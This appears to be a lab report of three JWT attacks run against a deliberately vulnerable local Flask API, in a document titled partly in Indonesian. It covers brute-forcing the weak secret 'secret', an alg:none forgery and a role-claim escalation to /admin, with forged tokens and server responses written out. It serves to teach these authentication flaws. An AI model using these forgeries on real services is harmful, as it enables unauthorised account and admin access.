# Attack Results — Broken Authentication / JWT lemah

Real execution logs, captured by actually running `app_vulnerable.py`
locally and then running each attack script against the live server.

- Target: `http://127.0.0.1:5050` (vulnerable Flask API, `app_vulnerable.py`)
- Date of run: Sun Nov 29 13:42:04 WIB 2026
- Python: 3.14.3, Flask 3.0.3, PyJWT 2.9.0, requests 2.32.3 (see `requirements.txt`)

All three attacks below were executed against a running server in this
session. Nothing in this file is a fabricated/expected example; it is
copy-pasted terminal output.

---

## Attack 1 — Brute-force the weak JWT secret

Script: `attack_1_bruteforce_secret.py`

```
=== Attack 1: Brute-force the JWT secret ===

[*] Step 1: logging in as regular user 'alice' to get a real token
    POST /login -> status 200
    body: {"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIifQ.d2OSEhQTXoXudSiLP-pHMf1xTfig0HD4lfdgZMtkc5c"}

[*] Captured token:
    eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIifQ.d2OSEhQTXoXudSiLP-pHMf1xTfig0HD4lfdgZMtkc5c

[*] Step 2: trying common secrets against the token signature
    tried '123456' -> failed (bad signature)
    tried 'password' -> failed (bad signature)
    tried 'admin' -> failed (bad signature)
    tried 'letmein' -> failed (bad signature)
    tried 'qwerty' -> failed (bad signature)
    tried 'secret' -> SUCCESS, signature verified

[+] SUCCESS: real JWT secret found = 'secret'
[+] Decoded payload with recovered secret: {'username': 'alice', 'role': 'user'}
```

**Result: SUCCESS.** The real server secret (`"secret"`) was recovered
by trying a short wordlist of common secrets against the HS256
signature of a legitimately issued token.

---

## Attack 2 — Forge a token with `alg: none`

Script: `attack_2_alg_none_forgery.py`

```
=== Attack 2: Forge token with alg 'none' ===

[*] Crafting unsigned token with payload: {'username': 'alice', 'role': 'user'}
[*] Forged alg=none token:
    eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIifQ.

[*] Sending forged token to GET /profile
    GET /profile -> status 200
    body: {"role":"user","username":"alice"}

[+] SUCCESS: server accepted the unsigned alg='none' token.
```

**Result: SUCCESS.** A completely unsigned token (header `{"alg":"none"}`,
empty signature segment) was accepted by `GET /profile`, returning
HTTP 200 with the forged claims.

---

## Attack 3 — Privilege escalation via role-claim tampering

Script: `attack_3_privilege_escalation.py`

```
=== Attack 3: Privilege escalation via role tampering ===

[*] Step 1: logging in as regular user 'alice'
    POST /login -> status 200
    body: {"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIifQ.d2OSEhQTXoXudSiLP-pHMf1xTfig0HD4lfdgZMtkc5c"}

[*] Step 2: confirming the real user token CANNOT access /admin
    GET /admin (as alice/user) -> status 403
    body: {"error":"forbidden: admin role required"}

[*] Step 3: forging a token with role tampered to 'admin'
    forged payload: {'username': 'alice', 'role': 'admin'}
    forged token: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6ImFkbWluIn0.

[*] Step 4: accessing GET /admin with the forged token
    GET /admin (forged role=admin) -> status 200
    body: {"message":"welcome to the admin panel","username":"alice"}

[+] SUCCESS: privilege escalation to admin succeeded.
```

**Result: SUCCESS.** The legitimate `alice` (role=`user`) token is
correctly rejected by `/admin` (HTTP 403). A forged, unsigned token
with the `role` claim changed to `admin` is accepted by `/admin`
(HTTP 200), proving the server trusts the role claim from the token
payload without any further server-side check.

---

## Summary

| Attack | Technique | Outcome |
|---|---|---|
| 1 | Brute-force weak JWT secret with a common-secrets wordlist | Secret `"secret"` recovered, signature verified |
| 2 | Forge token with `alg: none` (no signature) | Server accepted it on `GET /profile` (200 OK) |
| 3 | Tamper `role` claim to `admin` in a forged token | Server granted access to `GET /admin` (200 OK) |

All three vulnerabilities (weak secret, `alg:none` acceptance, and
blind trust in the `role` claim) were demonstrated end-to-end against
the live running API, not simulated.
